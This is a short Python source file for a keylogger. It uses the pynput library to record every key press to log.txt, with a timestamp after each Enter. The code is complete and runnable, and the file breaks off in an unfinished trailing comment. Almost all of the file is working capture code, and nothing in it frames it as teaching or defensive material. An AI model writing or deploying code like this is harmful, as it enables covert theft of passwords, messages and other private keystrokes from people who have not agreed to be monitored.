from pynput.keyboard import Listener, Key
from datetime import datetime

def write_to_file(key):
    letter = str(key).replace("'", "")

    # Convert special keys
    if key == Key.space:
        letter = ' '
    elif key == Key.enter:
        letter = '\n'
    elif key in [Key.shift, Key.shift_r, Key.ctrl_l, Key.ctrl_r]:
        letter = ''
    #elif isinstance(key, Key):
       # letter = ''  # Ignore other special keys

    with open("log.txt", 'a') as f:
        f.write(letter)
        if key == Key.enter:
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            f.write(f"[{timestamp}]\n")

# Start the key listener
with Listener(on_press=write_to_file) as l:
    l.join()
    # A simple code lik